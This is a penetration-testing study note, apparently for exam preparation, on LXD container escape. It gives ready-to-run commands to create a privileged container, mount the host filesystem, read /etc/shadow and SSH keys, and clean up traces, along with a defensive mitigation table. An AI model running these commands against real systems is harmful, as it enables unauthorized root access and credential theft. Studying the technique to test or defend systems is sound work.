#  LXD Container Escape
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The current user is a member of the `lxd` group, granting permissions to manage LXD containers.
>
> **FLOW:** VERIFY GROUP → ACQUIRE IMAGE → CREATE PRIVILEGED CONTAINER → MOUNT HOST FS → ROOT ACCESS
>
> **PRIMARY CHECKS:** `id | grep lxd`, `lxc image list`, `security.privileged=true`, `lxc config device add`
>
> **GOAL:** Bypass container isolation by creating a privileged LXD container, mounting the host's root filesystem into it, and achieving complete system compromise as `root`.

---

## 🎯 OBJECTIVE

Exploit the inherent trust placed in the `lxd` group. Because LXD allows group members to create and configure containers, an attacker can instantiate a privileged container, mount the host's `/` directory into it, and execute commands with full root privileges on the underlying host system.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick LXD Privilege Escalation Check
echo "[+] LXD group membership:"; id | grep lxd
echo "[+] Available LXC images:"; lxc image list 2>/dev/null
echo "[+] Existing containers:"; lxc list 2>/dev/null
echo "[+] Local container templates:"; ls -la *.tar.* 2>/dev/null
```

## Manual

### Prerequisite Verification
```bash
# 1. Confirm group membership
id
# Expected output: uid=1000(user) gid=1000(user) groups=1000(user),116(lxd)

# 2. Check LXD service status
systemctl status lxd
ps aux | grep lxd

# 3. Check LXD socket/directory permissions
ls -la /var/lib/lxd/
```

> [!CHECK]  
> **Look for:**
> - The `lxd` group in the `groups` or `id` output.
> - Pre-existing LXC images (`lxc image list`) or local `.tar.xz`/`.tar.gz` templates.
> - An initialized LXD environment (`lxd init` may be required if it's the first run).

---

# 🧭 02 — DECISION TREE

```text
                     USER IN 'lxd' GROUP
                          │
                          ▼
                 Is LXD initialized?
                 (lxc image list works?)
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Run 'lxd init'  Check for existing 
              (accept defaults)  images
                    │           │
                    └─────┬─────┘
                          ▼
                 Is a container image available?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Use Existing   Build/Import Image
              Image          (Alpine builder / .tar.xz)
                    │           │
                    └─────┬─────┘
                          ▼
                 Create Privileged Container
                 (-c security.privileged=true)
                          │
                          ▼
                 Mount Host Root FS
                 (source=/ path=/mnt/root)
                          │
                          ▼
                 Start & Exec Container → ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Using an Existing Image

> [!WHEN]  
> The system already has an LXC image downloaded (e.g., `ubuntu`, `alpine`).

### EXPLOIT
```bash
# 1. List available images
lxc image list

# 2. Initialize a privileged container named 'privesc'
lxc init ubuntu:20.04 privesc -c security.privileged=true

# 3. Mount the host's root filesystem into the container
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true

# 4. Start the container and execute a shell
lxc start privesc
lxc exec privesc /bin/bash

# 5. Navigate to the mounted host filesystem
cd /mnt/root/root
```

---

## Attack Vector 2 — Importing a Custom Image

> [!WHEN]  
> No images are available, but you have found or uploaded a container template (e.g., `ubuntu-template.tar.xz`).

### EXPLOIT
```bash
# 1. Import the local template
lxc image import ubuntu-template.tar.xz --alias ubuntutemp

# 2. Initialize privileged container
lxc init ubuntutemp privesc -c security.privileged=true

# 3. Mount host filesystem
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true

# 4. Start and access
lxc start privesc
lxc exec privesc /bin/bash
```

---

## Attack Vector 3 — Building an Alpine Image (Fallback)

> [!WHEN]  
> No images exist, and no templates are available. You must build one from scratch.

### EXPLOIT
```bash
# 1. Download the Alpine builder script
wget https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine
chmod +x build-alpine

# 2. Build the Alpine image (requires sudo/root for the build process)
sudo ./build-alpine

# 3. Import the generated tarball
lxc image import alpine*.tar.gz --alias alpine

# 4. Execute the standard privileged container workflow
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```

---

# 🧪 04 — VERIFICATION

Once inside the container, verify you have access to the host system:

```bash
# 1. Verify container is privileged
id
# Expected: uid=0(root) gid=0(root)

# 2. Verify host filesystem mount
ls -la /mnt/root
# Expected: Should show the host's root directory structure (etc, home, root, var)

# 3. Read host-sensitive files
cat /mnt/root/etc/shadow
cat /mnt/root/root/.ssh/id_rsa
```

> [!SUCCESS]  
> You have successfully escaped the container boundary and gained unrestricted `root` access to the underlying host operating system.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> LXD escapes leave persistent artifacts (containers, images, and potential backdoors). Clean up to maintain operational security.

### Action
```bash
# 1. Exit the container shell
exit

# 2. Stop and delete the privileged container
lxc stop privesc
lxc delete privesc --force

# 3. Remove imported images (if applicable)
lxc image delete ubuntutemp
lxc image delete alpine

# 4. Remove any backdoor users or SSH keys added to /mnt/root
# (Do this from the host or via the mounted path before deletion)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LXD CONTAINER ESCAPE WORKFLOW
│
├── 1. Verify: `id | grep lxd`
├── 2. Initialize: `lxd init` (if first time)
├── 3. Acquire Image: `lxc image list` OR `lxc image import` OR build Alpine
├── 4. Create: `lxc init <image> privesc -c security.privileged=true`
├── 5. Mount: `lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true`
├── 6. Access: `lxc start privesc` → `lxc exec privesc /bin/bash`
└── 7. Exploit: `cd /mnt/root` → Full host compromise
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Check Group | `id \| grep lxd` |
| List Images | `lxc image list` |
| Initialize LXD | `lxd init` (accept defaults) |
| Import Image | `lxc image import file.tar.xz --alias name` |
| Create Privileged | `lxc init <alias> privesc -c security.privileged=true` |
| Mount Host FS | `lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true` |
| Start Container | `lxc start privesc` |
| Exec Shell | `lxc exec privesc /bin/bash` |
| One-Liner (if 'alpine' exists) | `lxc init alpine pwn -c security.privileged=true && lxc config device add pwn host disk source=/ path=/mnt/root recursive=true && lxc start pwn && lxc exec pwn /bin/sh` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| LXD Group Abuse | Audit logs showing `lxc` commands executed by non-root users | **Remove users from the `lxd` group.** Treat `lxd` membership as equivalent to `root` or `sudo` access. |
| Privileged Containers | LXD logs showing `security.privileged=true` configurations | Enforce AppArmor/SELinux profiles; disable privileged container creation via LXD profiles. |
| Host FS Mounting | LXD device configuration logs showing `source=/` | Restrict device addition capabilities; monitor for `lxc config device add` commands. |
| Service Persistence | Unexpected LXD service running on non-container hosts | Disable and stop the LXD service (`systemctl disable --now lxd`) if not explicitly required. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **In LXD, group membership is root equivalence.** Unlike Docker, where escaping requires kernel vulnerabilities or misconfigured mounts, LXD explicitly grants the power to define container security boundaries to any user in the `lxd` group. By simply setting `security.privileged=true` and mounting `/`, the isolation boundary is voluntarily dissolved by the system's own design. Always check `id` immediately upon gaining access; if `lxd` is present, root is seconds away.

> [!TLDR]  
> **1. Check `lxd` group → 2. Get Image → 3. `lxc init` (privileged) → 4. Mount `/` → 5. `lxc exec` → 6. Host Root.**

---

This completes the **LXD Container Escape** entry for your field manual! 

Would you like to proceed to another Privilege Escalation topic (e.g., **SUID/SGID Abuse**, **Sudo Misconfigurations**, **Cron Jobs**), or move to a different section like **Pivoting & Tunneling**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

